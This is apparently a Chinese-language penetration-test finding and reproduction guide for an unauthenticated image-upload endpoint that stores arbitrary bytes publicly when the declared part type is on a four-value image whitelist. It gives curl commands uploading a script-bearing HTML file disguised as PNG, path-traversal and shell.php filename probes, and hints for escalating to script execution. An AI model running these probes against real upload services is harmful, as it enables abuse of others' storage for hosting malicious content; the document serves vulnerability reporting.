# 零鉴权 multipart 上传 → 客户端声明 Content-Type 四值白名单 → sha256 路径逐字节公网托管

## 0) 前置
- 零账号 / 零 Cookie / 零 Authorization，接口只要 multipart 单字段 `file`。
- `curl --noproxy '*'` 直连（本机代理会改写 multipart 或造成 000，是本类目标第一假阴性来源）。

## 1) 三发判定
```bash
T=https://<UPLOAD_HOST>; I=https://<IMG_HOST>

# 1.1 基线：合法 PNG
curl -sk --noproxy '*' -F 'file=@t.png;filename=t.png;type=image/png' "$T/" -w '\nHTTP=%{http_code}\n'
# → 200 {"success":true,"url":"$I/markcopy/<UTC_Y>/<UTC_M>/<sha256[:32]>.png"}

# 1.2 任意内容：纯 HTML 字节，part CT 声明 image/png
printf '<html><body><script>document.title="PWCHTML"</script>HTMLBODY</body></html>' > evil.html
curl -sk --noproxy '*' -F 'file=@evil.html;filename=purehtml.png;type=image/png' "$T/" -w '\nHTTP=%{http_code}\n'
# → 200 {"success":true,"url":".../<hash>.png"}

# 1.3 回读判据（三看：CT / 长度 / etag）
curl -sk --noproxy '*' -D - -o got.bin "$I/markcopy/<Y>/<M>/<hash>.png"
# → 200；content-type: image/png；content-length == 本地文件字节数；etag = 本地内容 md5
#   且逐条 grep 确认：无 Content-Security-Policy / 无 X-Content-Type-Options / 无 Content-Disposition
```

## 2) 判定矩阵（本轮实测）
| 动作 | 结果 |
|---|---|
| 合法 PNG | 200 + URL；回读 etag == 本地 md5（逐字节原样，不重编码） |
| HTML 声明 image/png | 200 + URL；回读正文 md5 一致（**不校验魔数**） |
| part CT = `image/svg+xml` / `text/html` / 空 / `image/png; charset=utf-8` / `IMAGE/PNG` / `image/x-png` | 全部 400 `{"success":false,"message":"仅支持 png/jpg/gif/webp 格式"}` |
| `filename=evil.svg` / `shell.php` / `../../../evil.png` | 200；扩展名只由 part CT 决定，文件名被丢弃 |
| query/form 传 `dir` / `path` / `name` / `prefix` | 全部忽略；落点恒 `/markcopy/<UTC年>/<UTC月>/<sha256[:32]>.<ext>` |
| file 传远程 URL / 额外 `url` 字段 | 无效（500 `Unrecognized Content-Type header value...` 或被忽略） |
| 目录列举 `/markcopy/`、改后缀 `.html/.svg/.PNG`/无后缀、`?response-content-type=text/html` | 404 或仍 `image/png` |

> 说明：错误文案声明四个白名单值（png/jpg/gif/webp），本轮仅 `image/png` 做了正向验证；另三值未逐一实测，别写成已验证。

## 3) 能力边界（别超卖）
回读 Content-Type 被强制为四种图片 MIME 之一，且响应无 CSP / 无 nosniff / 无 Content-Disposition；但浏览器**直接导航**该 URL 时按图片渲染、脚本不执行。
⇒ 本条确认的是：
**零鉴权任意内容写入公网对象存储 + 验证者可控四值 MIME + 内容哈希可预测路径（同内容幂等同 URL）**。
要升级为同源脚本执行，必须另找把该对象以 `text/html` 回吐的通道（同源代理/透传、`response-content-type` 覆盖类网关等），本环境未找到。

## 4) 失败时的常见原因
- 400「仅支持 png/jpg/gif/webp」→ part 的 Content-Type 必须严格等于四值之一（`curl -F` 的 `type=` 参数）；带参数、大小写变体、`image/x-png` 都不行。
- 200 但回读 404 → 必须用响应体里的 `url` 原样回读；不要改后缀、不要猜路径（文件名是内容 sha256[:32]）。
- 403 / 000 → 走了代理；改 `--noproxy '*'` 直连。
- 上传幂等：同内容重复上传返回同一 URL，不能据此判断"写入多次"。